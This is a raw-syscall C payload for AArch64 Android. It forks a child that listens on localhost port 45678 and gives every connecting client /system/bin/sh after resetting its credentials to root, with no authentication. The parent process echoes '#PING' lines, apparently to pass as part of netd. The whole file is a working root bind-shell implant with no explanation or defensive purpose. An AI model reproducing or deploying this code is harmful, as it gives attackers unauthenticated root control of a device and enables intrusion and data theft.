typedef unsigned long u64; typedef long s64; typedef unsigned int u32; typedef unsigned short u16; typedef unsigned char u8;
static inline s64 sys6(s64 n, s64 a, s64 b, s64 c, s64 d, s64 e, s64 f) {
    register s64 x0 __asm__("x0") = a, x1 __asm__("x1") = b, x2 __asm__("x2") = c,
                 x3 __asm__("x3") = d, x4 __asm__("x4") = e, x5 __asm__("x5") = f, x8 __asm__("x8") = n;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5), "r"(x8) : "memory");
    return x0;
}
static s64 sc_read(s64 fd, void *b, u64 n) { return sys6(63, fd, (s64)(u64)b, n, 0, 0, 0); }
static s64 sc_write(s64 fd, const void *b, u64 n) { return sys6(64, fd, (s64)(u64)b, n, 0, 0, 0); }
static s64 sc_close(s64 fd) { return sys6(57, fd, 0, 0, 0, 0, 0); }
static void sc_exit(int c) { sys6(93, c, 0, 0, 0, 0, 0); for (;;) {} }
static s64 sc_socket(int d, int t, int p) { return sys6(198, d, t, p, 0, 0, 0); }
static s64 sc_bind(s64 fd, const void *a, u64 l) { return sys6(200, fd, (s64)(u64)a, l, 0, 0, 0); }
static s64 sc_listen(s64 fd, int b) { return sys6(201, fd, b, 0, 0, 0, 0); }
static s64 sc_accept(s64 fd) { return sys6(202, fd, 0, 0, 0, 0, 0); }
static s64 sc_clone_child(void) { return sys6(220, 17, 0, 0, 0, 0, 0); }
static s64 sc_execve(const char *p, char *const av[], char *const ev[]) { return sys6(221, (s64)(u64)p, (s64)(u64)av, (s64)(u64)ev, 0, 0, 0); }
static s64 sc_dup3(s64 o, s64 n) { return sys6(24, o, n, 0, 0, 0, 0); }
static s64 sc_wait4(void) { return sys6(260, -1, 0, 1, 0, 0, 0); }
/* drop supplementary groups (netd inherits 3005(net_admin)) + reset gid/uid */
static s64 sc_setgroups0(void) { return sys6(159, 0, 0, 0, 0, 0, 0); }
static s64 sc_setgid0(void) { return sys6(144, 0, 0, 0, 0, 0, 0); }
static s64 sc_setuid0(void) { return sys6(146, 0, 0, 0, 0, 0, 0); }

static void child_loop(void) {
    s64 s = sc_socket(2, 1, 0);
    if (s < 0) sc_exit(1);
    unsigned char sa[16];
    for (int i = 0; i < 16; i++) sa[i] = 0;
    sa[0] = 2; sa[1] = 0; sa[2] = 0xB2; sa[3] = 0x6E; sa[4] = 127; sa[5] = 0; sa[6] = 0; sa[7] = 1;
    if (sc_bind(s, sa, 16) < 0) sc_exit(1);
    if (sc_listen(s, 8) < 0) sc_exit(1);
    for (;;) {
        s64 c = sc_accept(s);
        if (c < 0) { sc_wait4(); continue; }
        s64 p = sc_clone_child();
        if (p == 0) {
            sc_dup3(c, 0); sc_dup3(c, 1); sc_dup3(c, 2);
            if (s > 2) sc_close(s);
            if (c > 2) sc_close(c);
            /* clean root credentials: no supplementary groups */
            sc_setgroups0();
            sc_setgid0();
            sc_setuid0();
            char path[16];
            { const char *t = "/system/bin/sh"; for (int i = 0; i < 16; i++) path[i] = t[i]; }
            char a0[4]; a0[0] = 's'; a0[1] = 'h'; a0[2] = 0; a0[3] = 0;
            char *argv[2]; argv[0] = a0; argv[1] = 0;
            char e0[80];
            { const char *t = "PATH=/system/bin:/vendor/bin:/data/local/tmp"; int i = 0; while (t[i]) { e0[i] = t[i]; i++; } e0[i] = 0; }
            char *envp[2]; envp[0] = e0; envp[1] = 0;
            sc_execve(path, argv, envp);
            sc_exit(1);
        }
        if (c > 2) sc_close(c);
        sc_wait4();
    }
}

static void parent_loop(void) {
    char tgt[6]; tgt[0] = '#'; tgt[1] = 'P'; tgt[2] = 'I'; tgt[3] = 'N'; tgt[4] = 'G'; tgt[5] = 10;
    int st = 0;
    char b[256];
    for (;;) {
        s64 n = sc_read(0, b, sizeof(b));
        if (n <= 0) sc_exit(0);
        for (int i = 0; i < n; i++) {
            char ch = b[i];
            if (ch == tgt[st]) {
                st++;
                if (st == 6) { sc_write(1, tgt, 6); st = 0; }
            } else {
                st = (ch == tgt[0]) ? 1 : 0;
            }
        }
    }
}

__attribute__((noreturn)) void _start(void) {
    asm volatile("bti c");
    s64 pid = sc_clone_child();
    if (pid == 0) { child_loop(); sc_exit(0); }
    parent_loop(); sc_exit(0);
}
